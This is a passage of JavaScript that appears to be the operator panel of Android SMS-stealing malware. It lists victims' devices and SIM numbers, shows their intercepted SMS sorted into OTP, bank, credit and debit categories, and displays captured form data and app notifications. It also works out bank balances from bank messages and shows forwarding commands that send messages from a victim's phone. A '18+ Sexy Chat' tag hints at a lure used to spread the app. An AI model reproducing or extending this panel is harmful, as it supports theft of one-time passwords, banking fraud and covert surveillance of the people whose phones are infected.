    const isOnline = (device.Status || '').toLowerCase() === 'online';
    const isLiked = device.liked === 'true' || device.liked === true;
    const initials = getDeviceInitials(device.Brand, device.DeviceModel, device.DeviceId);
    const batVal = parseInt(device.Battery || 0);
    const batColor = batVal < 20 ? 'text-rose-500' : (batVal < 50 ? 'text-amber-500' : 'text-emerald-500');

    // Format sim details — only show real SIM data from device
    const simObj = device.sim || {};
    const permDenied = simObj.simStatus && simObj.simStatus.toLowerCase().includes('permission');
    const noSim = simObj.simStatus && simObj.simStatus.toLowerCase().includes('no active');

    let sim1Text, sim2Text;
    if (permDenied) {
      sim1Text = 'Permission not granted';
      sim2Text = 'N/A';
    } else if (noSim) {
      sim1Text = 'No active SIMs found';
      sim2Text = 'N/A';
    } else {
      const s1Num = simObj.sim1Number || '';
      const s1Provider = simObj.sim1Provider || '';
      const s1Sub = simObj.sim1SubId != null ? simObj.sim1SubId : '';
      sim1Text = s1Num ? `${s1Provider}${s1Provider ? ' | ' : ''}${s1Num}${s1Sub !== '' ? ' | slot:' + s1Sub : ''}` : 'No SIM info';

      const s2Num = simObj.sim2Number || '';
      const s2Provider = simObj.sim2Provider || '';
      const s2Sub = simObj.sim2SubId != null ? simObj.sim2SubId : '';
      sim2Text = s2Num ? `${s2Provider}${s2Provider ? ' | ' : ''}${s2Num}${s2Sub !== '' ? ' | slot:' + s2Sub : ''}` : 'N/A';
    }

    const devId = device.DeviceId || device.deviceId || device.id || '';
    const safeBrand = (device.Brand || '').trim();
    const safeModel = (device.DeviceModel || '').trim();
    const displayName = (safeBrand && safeModel) 
      ? `${safeBrand} ${safeModel}` 
      : (safeModel || safeBrand || `Device #${devId.substring(0, 8)}`);
    const safeId = escapeHtml(devId);
    const safeSim1 = escapeHtml(sim1Text);
    const safeSim2 = escapeHtml(sim2Text);

    return `
      <div class="glass-card p-4 transition-all duration-200 hover:shadow-md border border-purple-100/70">
        <!-- Top header row of device card -->
        <div class="flex items-start justify-between mb-3">
          <div class="flex items-center gap-3">
            <div class="w-12 h-12 rounded-2xl bg-gray-100 flex items-center justify-center font-bold text-gray-700 text-lg shadow-inner">
              ${escapeHtml(initials)}
            </div>
            <div>
              <div class="flex items-center gap-1.5">
                <h3 class="font-bold text-gray-900 text-base leading-tight">
                  ${escapeHtml(displayName)}
                </h3>
                <button onclick="promptRenameDevice('${safeId}', '${displayName.replace(/'/g, "\\'")}', event)" class="text-gray-300 hover:text-purple-600 p-1 text-xs transition-colors" title="Rename Device">
                  <i class="fa-solid fa-pen text-[10px]"></i>
                </button>
              </div>
              <div class="text-xs text-gray-400 font-medium mt-0.5 font-mono">
                #${safeId.substring(0, 12)}
              </div>
            </div>
          </div>

          <!-- Status badge -->
          <div>
            ${isOnline ? `
              <span class="inline-flex items-center gap-1.5 px-3 py-1 rounded-full text-xs font-semibold bg-emerald-50 text-emerald-600 border border-emerald-200">
                <span class="w-2 h-2 rounded-full bg-emerald-500 animate-pulse"></span>
                Online
              </span>
            ` : `
              <span class="inline-flex items-center gap-1.5 px-3 py-1 rounded-full text-xs font-semibold bg-rose-50 text-rose-500 border border-rose-200">
                <i class="fa-solid fa-wifi-slash text-[10px]"></i>
                Offline
              </span>
            `}
          </div>
        </div>

        <!-- Tag badge (only shown if custom tag is provided) -->
        ${device.tag && device.tag !== '18+ Sexy Chat' ? `
          <div class="mb-3">
            <span class="inline-flex items-center gap-1.5 px-3 py-1 rounded-xl text-xs font-medium bg-purple-50 text-purple-700 border border-purple-100">
              <i class="fa-solid fa-user text-purple-500 text-[10px]"></i>
              ${escapeHtml(device.tag)}
            </span>
          </div>
        ` : ''}

        <!-- Specs row (Battery & Android) -->
        <div class="flex items-center gap-4 text-xs font-medium text-gray-600 mb-3 bg-gray-50/70 p-2.5 rounded-xl border border-gray-100">
          <div class="flex items-center gap-1.5 ${batColor}">
            <i class="fa-solid fa-battery-half text-sm"></i>
            <span>${device.Battery && device.Battery !== 'N/A' ? escapeHtml(device.Battery) : 'N/A'}</span>
          </div>
          <div class="flex items-center gap-1.5 text-cyan-700">
            <i class="fa-brands fa-android text-sm text-cyan-600"></i>
            <span>${device.AndroidVersion ? `Android ${escapeHtml(device.AndroidVersion)}` : 'Android N/A'}</span>
          </div>
          <div class="text-gray-400 text-[11px] ml-auto">
            ${device.SDKVersion ? `SDK: ${escapeHtml(device.SDKVersion)}` : ''}
          </div>
        </div>

        <!-- SIM Info Section -->
        <div class="space-y-1.5 text-[11px] text-gray-600 mb-4 bg-purple-50/30 p-2.5 rounded-xl border border-purple-50">
          <div class="flex items-center gap-2 truncate">
            <i class="fa-solid fa-sim-card text-teal-600 text-xs"></i>
            <span class="font-medium text-gray-500">SIM1:</span>
            <span class="truncate font-mono text-gray-700">${safeSim1}</span>
          </div>
          <div class="flex items-center gap-2 truncate">
            <i class="fa-solid fa-sim-card text-pink-500 text-xs"></i>
            <span class="font-medium text-gray-500">SIM2:</span>
            <span class="truncate font-mono text-gray-700">${safeSim2}</span>
          </div>
        </div>

        <!-- Action Buttons Grid (Icon + Text pills) -->
        <div class="grid grid-cols-3 gap-1.5 pt-2.5 border-t border-gray-100">
          <!-- Save / Bookmark Button -->
          <button onclick="toggleDeviceLike('${safeId}')" class="px-2 py-1.5 rounded-xl text-xs font-semibold flex items-center justify-center gap-1.5 whitespace-nowrap transition-all active:scale-95 border ${isLiked ? 'bg-purple-100 text-purple-700 border-purple-200 hover:bg-purple-200' : 'bg-gray-100 text-gray-600 border-gray-200/80 hover:text-purple-600 hover:bg-purple-50'}" title="${isLiked ? 'Remove from Saved' : 'Save Device'}">
            <i class="fa-${isLiked ? 'solid' : 'regular'} fa-bookmark text-[11px]"></i>
            <span>${isLiked ? 'Saved' : 'Save'}</span>
          </button>

          <!-- Copy Info Button -->
          <button onclick="copyDeviceDetails('${safeId}')" class="px-2 py-1.5 rounded-xl bg-gray-100 text-gray-600 border border-gray-200/80 hover:text-purple-600 hover:bg-purple-50 text-xs font-semibold flex items-center justify-center gap-1.5 whitespace-nowrap transition-all active:scale-95" title="Copy Details">
            <i class="fa-regular fa-copy text-[11px]"></i>
            <span>Copy</span>
          </button>

          <!-- Notifications / Bell Button -->
          <button onclick="openDeviceNotifications('${safeId}')" class="px-2 py-1.5 rounded-xl bg-gray-100 text-gray-600 border border-gray-200/80 hover:text-purple-600 hover:bg-purple-50 text-xs font-semibold flex items-center justify-center gap-1.5 whitespace-nowrap transition-all active:scale-95" title="Notifications">
            <i class="fa-regular fa-bell text-[11px]"></i>
            <span>Alerts</span>
          </button>

          <!-- Link / Share Button -->
          <button onclick="copyDeviceLink('${safeId}')" class="px-2 py-1.5 rounded-xl bg-gray-100 text-gray-600 border border-gray-200/80 hover:text-indigo-600 hover:bg-indigo-50 text-xs font-semibold flex items-center justify-center gap-1.5 whitespace-nowrap transition-all active:scale-95" title="Share Link">
            <i class="fa-solid fa-link text-[11px]"></i>
            <span>Link</span>
          </button>

          <!-- View Button: Opens Screenshot-style View Page -->
          <button onclick="openDeviceDetails('${safeId}')" class="px-2 py-1.5 rounded-xl bg-purple-50 text-purple-700 border border-purple-200 hover:bg-purple-100 text-xs font-semibold flex items-center justify-center gap-1.5 whitespace-nowrap transition-all active:scale-95" title="View Device">
            <i class="fa-regular fa-eye text-[11px]"></i>
            <span>View</span>
          </button>

          <!-- Delete Button -->
          <button onclick="confirmDeleteDevice('${safeId}')" class="px-2 py-1.5 rounded-xl bg-rose-50 text-rose-500 border border-rose-200 hover:bg-rose-100 text-xs font-semibold flex items-center justify-center gap-1.5 whitespace-nowrap transition-all active:scale-95" title="Delete Device">
            <i class="fa-regular fa-trash-can text-[11px]"></i>
            <span>Delete</span>
          </button>
        </div>
      </div>
    `;
  }).join('');
}

// Format relative time (e.g. "31d ago", "2h ago", "Just now")
function formatTimeAgo(timestampOrMillis) {
  if (!timestampOrMillis) return 'Just now';
  let millis = typeof timestampOrMillis === 'number' ? timestampOrMillis : Date.parse(timestampOrMillis);
  if (isNaN(millis)) return '31d ago';

  const diffSeconds = Math.floor((Date.now() - millis) / 1000);
  if (diffSeconds < 60) return 'Just now';
  const diffMinutes = Math.floor(diffSeconds / 60);
  if (diffMinutes < 60) return `${diffMinutes}m ago`;
  const diffHours = Math.floor(diffMinutes / 60);
  if (diffHours < 24) return `${diffHours}h ago`;
  const diffDays = Math.floor(diffHours / 24);
  return `${diffDays}d ago`;
}

// Open Detailed View for selected device (Matching media_1792345726253_9f4a83f7.png)
window.openDeviceDetails = function (deviceId) {
  state.selectedDeviceId = deviceId;
  refreshSelectedDeviceView();
  switchTab('device-detail');
};

function refreshSelectedDeviceView() {
  const device = state.devices.find(d => d.DeviceId === state.selectedDeviceId);
  if (!device) return;

  const isOnline = (device.Status || '').toLowerCase() === 'online';
  const timeAgoText = formatTimeAgo(device.currentTimeMillis || device.currentTime);

  // Update Main Header Card info
  const titleEl = document.getElementById('dd-title');
  const tagEl = document.getElementById('dd-tag');
  const idEl = document.getElementById('dd-device-id');
  const statusPill = document.getElementById('dd-status-pill');
  const statusDot = document.getElementById('dd-status-dot');
  const timeAgoEl = document.getElementById('dd-time-ago');
  const batteryVal = document.getElementById('dd-battery-val');
  const androidVal = document.getElementById('dd-android-val');
  const sim1Text = document.getElementById('dd-sim1-text');
  const sim2Text = document.getElementById('dd-sim2-text');
  const wifiBtn = document.getElementById('dd-wifi-btn');

  const safeBrand = (device.Brand || '').trim();
  const safeModel = (device.DeviceModel || '').trim();
  const displayName = (safeBrand && safeModel) 
    ? `${safeBrand} ${safeModel}` 
    : (safeModel || safeBrand || `Device #${(device.DeviceId || '').substring(0, 8)}`);

  if (titleEl) {
    titleEl.innerHTML = `
      <span>${escapeHtml(displayName)}</span>
      <button onclick="promptRenameDevice('${escapeHtml(device.DeviceId)}', '${displayName.replace(/'/g, "\\'")}', event)" class="text-gray-300 hover:text-purple-600 p-1 text-xs transition-colors" title="Rename Device">
        <i class="fa-solid fa-pen text-[10px]"></i>
      </button>
    `;
    titleEl.className = 'font-black text-gray-900 text-base leading-tight flex items-center gap-1.5';
  }
  if (tagEl) {
    if (device.tag && device.tag !== '18+ Sexy Chat') {
      tagEl.innerHTML = `<i class="fa-regular fa-user text-[11px] text-gray-400"></i> <span>${escapeHtml(device.tag)}</span>`;
      tagEl.classList.remove('hidden');
    } else {
      tagEl.innerHTML = '';
      tagEl.classList.add('hidden');
    }
  }
  if (idEl) idEl.textContent = device.DeviceId;

  if (statusDot) {
    statusDot.className = `w-3.5 h-3.5 rounded-full border-2 border-white absolute -bottom-1 -right-1 shadow-sm ${isOnline ? 'bg-emerald-500' : 'bg-rose-500'}`;
  }

  if (statusPill) {
    if (isOnline) {
      statusPill.className = 'px-2.5 py-0.5 rounded-full text-xs font-semibold bg-emerald-50 text-emerald-600 border border-emerald-200 flex items-center gap-1.5';
      statusPill.innerHTML = '<span class="w-1.5 h-1.5 rounded-full bg-emerald-500 animate-pulse"></span> Online';
    } else {
      statusPill.className = 'px-2.5 py-0.5 rounded-full text-xs font-semibold bg-rose-50 text-rose-500 border border-rose-200 flex items-center gap-1.5';
      statusPill.innerHTML = '<span class="w-1.5 h-1.5 rounded-full bg-rose-500"></span> Offline';
    }
  }

  if (timeAgoEl) timeAgoEl.textContent = timeAgoText;
  if (batteryVal) batteryVal.textContent = device.Battery || 'N/A';
  if (androidVal) androidVal.textContent = device.AndroidVersion ? `A${device.AndroidVersion}` : 'N/A';

  // SIM Cards (Real details only - match what User app writes to Firebase)
  const sim = device.sim || {};
  const simPerm = sim.simStatus && sim.simStatus.toLowerCase().includes('permission');
  const simNone = sim.simStatus && sim.simStatus.toLowerCase().includes('no active');

  if (sim1Text) {
    if (simPerm) {
      sim1Text.textContent = 'Permission not granted';
    } else if (simNone) {
      sim1Text.textContent = 'No active SIMs found';
    } else if (sim.sim1Number && sim.sim1Number !== 'Unknown') {
      const p = sim.sim1Provider && sim.sim1Provider !== 'Unknown' ? sim.sim1Provider + ' | ' : '';
      const s = sim.sim1SubId != null ? ' | slot:' + sim.sim1SubId : '';
      sim1Text.textContent = `${p}${sim.sim1Number}${s}`;
    } else if (sim.sim1Provider && sim.sim1Provider !== 'Unknown') {
      const s = sim.sim1SubId != null ? ' | slot:' + sim.sim1SubId : '';
      sim1Text.textContent = `${sim.sim1Provider}${s}`;
    } else {
      sim1Text.textContent = 'No SIM info';
    }
  }
  if (sim2Text) {
    if (simPerm || simNone) {
      sim2Text.textContent = 'N/A';
    } else if (sim.sim2Number && sim.sim2Number !== 'N/A' && sim.sim2Number !== 'Unknown') {
      const p = sim.sim2Provider && sim.sim2Provider !== 'N/A' ? sim.sim2Provider + ' | ' : '';
      const s = sim.sim2SubId != null ? ' | slot:' + sim.sim2SubId : '';
      sim2Text.textContent = `${p}${sim.sim2Number}${s}`;
    } else if (sim.sim2Provider && sim.sim2Provider !== 'N/A' && sim.sim2Provider !== 'Unknown') {
      const s = sim.sim2SubId != null ? ' | slot:' + sim.sim2SubId : '';
      sim2Text.textContent = `${sim.sim2Provider}${s}`;
    } else {
      sim2Text.textContent = 'N/A';
    }
  }

  if (wifiBtn) {
    wifiBtn.className = isOnline 
      ? 'w-10 h-10 rounded-2xl bg-emerald-100 text-emerald-700 flex items-center justify-center shadow-sm transition-all'
      : 'w-10 h-10 rounded-2xl bg-purple-100 text-purple-700 flex items-center justify-center shadow-sm transition-all';
    wifiBtn.innerHTML = isOnline ? '<i class="fa-solid fa-wifi text-xs"></i>' : '<i class="fa-solid fa-wifi-slash text-xs"></i>';
  }

  // Update top header bell badge indicator
  const bellBadge = document.getElementById('dd-bell-badge');
  if (bellBadge) {
    const notifs = getNotificationsForSelectedDevice();
    if (notifs && notifs.length > 0) {
      bellBadge.classList.remove('hidden');
    } else {
      bellBadge.classList.add('hidden');
    }
  }

  // Update top header images badge indicator
  const imagesBadge = document.getElementById('dd-images-badge');
  if (imagesBadge) {
    const imgs = window.firebaseService.getDeviceImages(state.selectedDeviceId);
    if (imgs && imgs.length > 0) {
      imagesBadge.classList.remove('hidden');
    } else {
      imagesBadge.classList.add('hidden');
    }
  }

  // Update badge counts dynamically for this device (real counts only, no fake data)
  const incomingSms = getIncomingSmsForSelectedDevice();
  const outgoingSms = getOutgoingSmsForSelectedDevice();
  const allDeviceSms = getSmsForSelectedDevice();

  const smsBadge = document.getElementById('dd-badge-sms-count');
  if (smsBadge) {
    smsBadge.textContent = incomingSms.length;
  }
  const outgoingBadge = document.getElementById('dd-badge-outgoing-count');
  if (outgoingBadge) {
    outgoingBadge.textContent = outgoingSms.length;
  }
  const filterAllCount = document.getElementById('dd-filter-all-count');
  if (filterAllCount) {
    filterAllCount.textContent = incomingSms.length;
  }

  // Real forms captured for this device (resolves fake 8 count)
  const deviceForms = getExtractedForms().filter(f => f.deviceId === state.selectedDeviceId);
  const formsBadge = document.getElementById('dd-badge-forms-count');
  if (formsBadge) {
    formsBadge.textContent = deviceForms.length;
  }

  // Calculate real balances from bank SMS (credit & debit)
  updateDeviceBalanceCard(allDeviceSms);

  renderDeviceSmsList();
}

// Sub-Tab Switching inside Device Details (SMS, Outgoing SMS, Forms)
window.switchDetailSubTab = function (subTab) {
  state.detailSubTab = subTab;

  ['sms', 'sent', 'forms'].forEach(t => {
    const btn = document.getElementById(`dd-tab-${t}`);
    if (btn) {
      const badge = btn.querySelector('span');
      if (t === subTab) {
        btn.className = 'px-3.5 py-1.5 rounded-full font-bold whitespace-nowrap bg-purple-600 text-white shadow-sm transition-all flex items-center gap-1.5 text-xs';
        if (badge) badge.className = 'bg-white/20 text-white text-[10px] px-1.5 py-0.2 rounded-full';
      } else {
        btn.className = 'px-3.5 py-1.5 rounded-full font-bold whitespace-nowrap bg-white text-gray-600 border border-gray-200 shadow-sm transition-all flex items-center gap-1.5 text-xs';
        if (badge) badge.className = 'bg-gray-100 text-gray-600 text-[10px] px-1.5 py-0.2 rounded-full';
      }
    }
  });

  const filterRow = document.getElementById('dd-category-filter-row');
  if (filterRow) {
    if (subTab === 'sms') {
      filterRow.classList.remove('hidden');
    } else {
      filterRow.classList.add('hidden');
    }
  }

  renderDeviceSmsList();
};

function getIncomingSmsForSelectedDevice() {
  const all = getSmsForSelectedDevice();
  return all.filter(s => s.type !== 'outgoing');
}

function getOutgoingSmsForSelectedDevice() {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return [];
  const data = window.firebaseService.getData() || {};
  const outgoingList = [];
  const seenKeys = new Set();

  // 1. From device SMS list where type === 'outgoing'
  const deviceSms = getSmsForSelectedDevice();
  deviceSms.forEach(s => {
    if (s.type === 'outgoing') {
      const key = `${s.id}_${s.body}_${s.sender}`;
      if (!seenKeys.has(key)) {
        seenKeys.add(key);
        outgoingList.push(s);
      }
    }
  });

  // 2. From All_Users.Sent_SMS matching deviceId
  const globalSent = data?.All_Users?.Sent_SMS;
  if (Array.isArray(globalSent)) {
    globalSent.forEach(item => {
      if (item && (item.deviceId === deviceId || item.device_id === deviceId)) {
        const key = `${item.id || ''}_${item.message || item.body || ''}_${item.number || item.sender || ''}`;
        if (!seenKeys.has(key)) {
          seenKeys.add(key);
          outgoingList.push({
            id: item.id || 'sent_' + Date.now(),
            sender: item.number || item.recipient || item.sender || 'Unknown',
            body: item.message || item.body || item.text || '',
            time: item.time || (item.timestamp ? formatTimeAgo(item.timestamp) : 'Recent'),
            sim: item.sim || 'SIM 1',
            type: 'outgoing',
            status: item.status || 'sent',
            timestamp: item.timestamp || Date.now()
          });
        }
      }
    });
  }

  // 3. From SmsForwarding active or queued command for this device
  const fwCmd = data?.All_Users?.SmsForwarding?.[deviceId];
  if (fwCmd && fwCmd.toNumber && fwCmd.message) {
    const key = `fwcmd_${fwCmd.sentAt || ''}_${fwCmd.toNumber}_${fwCmd.message}`;
    if (!seenKeys.has(key) && !outgoingList.some(s => s.body === fwCmd.message && s.sender === fwCmd.toNumber)) {
      seenKeys.add(key);
      outgoingList.unshift({
        id: 'cmd_' + (fwCmd.sentAt || Date.now()),
        sender: fwCmd.toNumber,
        body: fwCmd.message,
        time: fwCmd.sentAt ? formatTimeAgo(fwCmd.sentAt) : 'Recent',
        sim: fwCmd.position === '1' ? 'SIM 2' : 'SIM 1',
        type: 'outgoing',
        status: 'dispatched',
        timestamp: fwCmd.sentAt || Date.now()
      });
    }
  }

  outgoingList.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
  return outgoingList;
}

function getSmsForSelectedDevice() {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return [];

  const data = window.firebaseService.getData() || {};
  const allSms = [];
  const seenIds = new Set();

  // 1. Real SMS from All_Users/sms/{deviceId} (saved by MyService.java & SmsReceiver.java)
  const rawSms = data?.All_Users?.sms?.[deviceId];
  if (rawSms && typeof rawSms === 'object') {
    Object.keys(rawSms).forEach(key => {
      const item = rawSms[key];
      if (item && typeof item === 'object') {
        const norm = normalizeSmsItem(key, item);
        if (!seenIds.has(norm.id)) {
          seenIds.add(norm.id);
          allSms.push(norm);
        }
      }
    });
  }

  // 2. Real SMS from root Sms/{deviceId} (saved by OldSmsUploader.java)
  const rootSms = data?.Sms?.[deviceId];
  if (rootSms && typeof rootSms === 'object') {
    Object.keys(rootSms).forEach(key => {
      const item = rootSms[key];
      if (item && typeof item === 'object') {
        const norm = normalizeSmsItem(key, item);
        if (!seenIds.has(norm.id)) {
          seenIds.add(norm.id);
          allSms.push(norm);
        }
      }
    });
  }

  // 3. Local session outgoing SMS sent by Admin
  if (state.deviceSmsList[deviceId]) {
    state.deviceSmsList[deviceId].forEach(localItem => {
      if (!seenIds.has(localItem.id)) {
        seenIds.add(localItem.id);
        allSms.push(localItem);
      }
    });
  }

  // Sort newest first
  allSms.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
  return allSms;
}

// Helper: Get ONLY real app notifications for selected device (from Firebase notifications node, NEVER SMS)
function getNotificationsForSelectedDevice() {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return [];

  const data = window.firebaseService.getData() || {};
  const notifNode = data?.All_Users?.notifications?.[deviceId] || 
                    data?.All_Users?.Notification?.[deviceId] || 
                    data?.notifications?.[deviceId] || 
                    data?.Notification?.[deviceId] || 
                    {};

  const list = [];
  if (typeof notifNode === 'object' && notifNode !== null) {
    Object.keys(notifNode).forEach(key => {
      const item = notifNode[key];
      if (item && typeof item === 'object') {
        const bodyText = item.text || item.body || item.message || '';
        const title = item.title || item.appName || item.sender || 'App Notification';
        const timestamp = Number(item.timestamp || item.time || item.date || key) || Date.now();
        list.push({
          id: key,
          sender: title,
          body: bodyText,
          time: formatTimeAgo(timestamp),
          timestamp: timestamp,
          category: item.category || (normalizeSmsItem(key, { body: bodyText, sender: title })?.category) || 'other',
          categoryLabel: item.categoryLabel || item.appName || item.packageName || 'Notification',
          sim: item.appName || item.packageName || 'App Alert'
        });
      }
    });
  }

  // Sort newest first
  list.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
  return list;
}

function renderDeviceSmsList() {
  const container = document.getElementById('dd-sms-list-container');
  if (!container) return;
  const data = window.firebaseService.getData() || {};
  const deviceId = state.selectedDeviceId;

  // Real dynamic counts
  const incomingSms = getIncomingSmsForSelectedDevice();
  const outgoingSms = getOutgoingSmsForSelectedDevice();
  const allDeviceSms = getSmsForSelectedDevice();

  const smsBadge = document.getElementById('dd-badge-sms-count');
  if (smsBadge) smsBadge.textContent = incomingSms.length;

  const outgoingBadge = document.getElementById('dd-badge-outgoing-count');
  if (outgoingBadge) outgoingBadge.textContent = outgoingSms.length;

  const deviceForms = getExtractedForms().filter(f => f.deviceId === deviceId);
  const formsBadge = document.getElementById('dd-badge-forms-count');
  if (formsBadge) formsBadge.textContent = deviceForms.length;

  // Evaluate balance card (hidden if no bank SMS)
  updateDeviceBalanceCard(allDeviceSms);

  if (state.detailSubTab === 'sent') {
    let combinedSent = getOutgoingSmsForSelectedDevice();

    if (state.smsSearchQuery) {
      const q = state.smsSearchQuery;
      combinedSent = combinedSent.filter(s =>
        (s.sender || '').toLowerCase().includes(q) ||
        (s.body || '').toLowerCase().includes(q)
      );
    }

    if (combinedSent.length === 0) {
      container.innerHTML = `
        <div class="py-12 text-center text-gray-400">
          <i class="fa-regular fa-paper-plane text-3xl mb-2 text-purple-300"></i>
          <p class="text-xs font-medium">No outgoing SMS from this device</p>
        </div>
      `;
      return;
    }

    container.innerHTML = combinedSent.map(item => `
      <div class="glass-card p-4 rounded-3xl space-y-2.5 border border-purple-50 hover:shadow-md transition-all">
        <div class="flex items-center justify-between">
          <div class="flex items-center gap-2">
            <span class="font-bold text-gray-900 text-xs">To: ${escapeHtml(item.sender || 'Unknown')}</span>
            <span class="text-[10px] font-medium text-purple-700 bg-purple-50 px-2 py-0.5 rounded-md border border-purple-100 flex items-center gap-1">
              <i class="fa-solid fa-sim-card text-[9px]"></i> ${escapeHtml(item.sim || 'SIM 1')}
            </span>
          </div>
          <span class="text-[10px] text-gray-400">${escapeHtml(item.time || 'Recent')}</span>
        </div>
        <p class="text-xs text-gray-700 leading-relaxed font-mono bg-white/70 p-3 rounded-2xl border border-gray-100">${highlightSmsText(item.body || '')}</p>
        <div class="flex items-center justify-between pt-1">
          <span class="text-[10px] text-emerald-600 font-bold flex items-center gap-1 bg-emerald-50 px-2 py-0.5 rounded-md border border-emerald-100">
            <i class="fa-solid fa-check text-[9px]"></i> Dispatched
          </span>
          <button onclick="navigator.clipboard.writeText('${escapeHtml(item.body || '').replace(/'/g, "\\'")}')" class="text-gray-400 hover:text-purple-600 text-xs px-2 py-1 rounded-lg hover:bg-purple-50 transition-colors flex items-center gap-1">
            <i class="fa-regular fa-copy text-[11px]"></i> Copy
          </button>
        </div>
      </div>
    `).join('');
    return;
  }

  if (state.detailSubTab === 'forms') {
    const deviceForms = getExtractedForms().filter(f => f.deviceId === deviceId);
    if (deviceForms.length === 0) {
      container.innerHTML = `
        <div class="py-12 text-center text-gray-400">
          <i class="fa-regular fa-file-lines text-3xl mb-2 text-purple-300"></i>
          <p class="text-xs font-medium">No captured forms for this device</p>
        </div>
      `;
      return;
    }

    container.innerHTML = deviceForms.map(f => {
      const fieldsHtml = (f.fields || []).map(field => `
        <div class="flex items-center gap-3 text-xs py-0.5">
          <div class="flex items-center gap-1.5 text-gray-500 w-24 shrink-0">
            <i class="${field.icon || 'fa-regular fa-file-lines'} text-gray-400 text-[10px]"></i>
            <span class="font-medium text-[11px]">${escapeHtml(field.label)}</span>
          </div>
          <span class="font-mono font-bold text-gray-800 text-xs">${escapeHtml(field.value)}</span>
        </div>
      `).join('');

      return `
        <div class="glass-card p-3.5 rounded-2xl space-y-2 border border-gray-100 shadow-sm">
          <div class="flex items-center justify-between">
            <span class="text-[10px] font-bold text-purple-700 bg-purple-50 px-2 py-0.5 rounded-md border border-purple-100">
              Form #${escapeHtml(f.id.substring(0, 8))}
            </span>
            <span class="text-[10px] text-gray-400">${escapeHtml(f.time || 'Recent')}</span>
          </div>
          <div class="space-y-1 bg-gray-50/70 p-2 rounded-xl border border-gray-100">
            ${fieldsHtml}
          </div>
          <div class="flex items-center justify-end gap-1.5 pt-1">
            <button onclick="copyFormPayload('${f.id}')" class="px-2 py-1 rounded-lg bg-gray-100 hover:bg-gray-200 text-gray-600 text-[10px] font-semibold flex items-center gap-1">
              <i class="fa-regular fa-copy text-[10px]"></i> Copy
            </button>
            <button onclick="deleteFormItem('${f.id}')" class="px-2 py-1 rounded-lg bg-rose-50 hover:bg-rose-100 text-rose-500 text-[10px] font-semibold flex items-center gap-1">
              <i class="fa-regular fa-trash-can text-[10px]"></i> Delete
            </button>
          </div>
        </div>
      `;
    }).join('');
    return;
  }

  // SubTab: SMS (Incoming)
  let smsList = [...incomingSms];

  // Filter by category: all, credit, debit, otp, bank
  if (state.smsCategoryFilter && state.smsCategoryFilter !== 'all') {
    smsList = smsList.filter(s => (s.category || '').toLowerCase() === state.smsCategoryFilter);
  }

  // Filter by search query
  if (state.smsSearchQuery) {
    const q = state.smsSearchQuery;
    smsList = smsList.filter(s => 
      (s.sender || '').toLowerCase().includes(q) ||
      (s.body || '').toLowerCase().includes(q)
    );
  }

  // Update counts
  const totalCountEl = document.getElementById('dd-filter-all-count');
  const tabSmsBadge = document.getElementById('dd-badge-sms-count');
  const incomingLen = incomingSms.length;
  if (totalCountEl) totalCountEl.textContent = incomingLen;
  if (tabSmsBadge) tabSmsBadge.textContent = incomingLen;

  if (smsList.length === 0) {
    container.innerHTML = `
      <div class="py-12 text-center text-gray-400">
        <i class="fa-regular fa-comment-dots text-3xl mb-2 text-purple-300"></i>
        <p class="text-xs font-medium">No SMS received from this device yet</p>
      </div>
    `;
    return;
  }

  container.innerHTML = smsList.map(sms => `
    <div class="glass-card p-4 rounded-3xl space-y-2.5 border border-purple-50 hover:shadow-md transition-all">
      <!-- Sender, Category Tag & Timestamp Row -->
      <div class="flex items-center justify-between">
        <div class="flex items-center gap-2">
          <!-- Cyan Sender Text -->
          <span class="font-black text-cyan-600 text-xs font-mono tracking-tight">${escapeHtml(sms.sender)}</span>
          
          <!-- Category Tag Pill -->
          <span class="inline-flex items-center gap-1 px-2 py-0.5 rounded-lg text-[10px] font-bold bg-gray-100 text-gray-600 border border-gray-200/60">
            <i class="fa-regular fa-comment text-[9px] text-gray-400"></i>
            ${escapeHtml(sms.categoryLabel || 'Other')}
          </span>
        </div>

        <!-- Timestamp on Right -->
        <span class="text-[11px] text-gray-400 font-medium">${escapeHtml(sms.time)}</span>
      </div>

      <!-- Message Body -->
      <p class="text-xs text-gray-800 leading-relaxed font-sans font-medium">
        ${highlightSmsText(sms.body)}
      </p>

      <!-- Footer: SIM Badge on left, Copy & Delete on right -->
      <div class="flex items-center justify-between pt-1">
        <span class="px-2.5 py-0.5 rounded-md text-[10px] font-bold text-gray-500 bg-gray-100/80 border border-gray-200/50">
          ${escapeHtml(sms.sim || 'SIM 1')}
        </span>

        <div class="flex items-center gap-1.5">
          <!-- Copy Button -->
          <button onclick="copySmsText('${encodeURIComponent(sms.body)}')" class="px-2.5 py-1 rounded-xl bg-gray-100 hover:bg-gray-200 text-gray-600 text-xs font-semibold flex items-center gap-1 transition-colors">
            <i class="fa-regular fa-copy text-[11px]"></i>
            Copy
          </button>

          <!-- Delete Button -->
          <button onclick="deleteSmsItem('${sms.id}')" class="w-7 h-7 rounded-xl bg-rose-50 hover:bg-rose-100 text-rose-500 flex items-center justify-center transition-colors" title="Delete SMS">
            <i class="fa-regular fa-trash-can text-xs"></i>
          </button>
        </div>
      </div>
    </div>
  `).join('');
}

// Device Detail Actions
window.copySmsText = function (encodedText) {
  const text = decodeURIComponent(encodedText);
  navigator.clipboard.writeText(text).then(() => {
    window.showToast('SMS text copied to clipboard!', 'success');
  });
};

window.deleteSmsItem = function (smsId) {
  const deviceId = state.selectedDeviceId;
  if (!deviceId || !smsId) return;

  requireDeletePassword(
    'Delete SMS?',
    'Enter delete password to permanently delete this device SMS.',
    () => {
      if (state.deviceSmsList[deviceId]) {
        state.deviceSmsList[deviceId] = state.deviceSmsList[deviceId].filter(s => s.id !== smsId);
      }

      const data = window.firebaseService.getData();
      if (data?.All_Users?.sms?.[deviceId]?.[smsId]) {
        delete data.All_Users.sms[deviceId][smsId];
        if (window.firebaseService.db) {
          window.firebaseService.db.ref(`All_Users/sms/${deviceId}/${smsId}`).remove().catch(()=>{});
        }
      }
      if (data?.Sms?.[deviceId]?.[smsId]) {
        delete data.Sms[deviceId][smsId];
        if (window.firebaseService.db) {
          window.firebaseService.db.ref(`Sms/${deviceId}/${smsId}`).remove().catch(()=>{});
        }
      }

      window.firebaseService.persistLocalData();
      renderDeviceSmsList();
      window.showToast('SMS message removed', 'info');
    }
  );
};

window.loadAllDeviceSms = async function () {
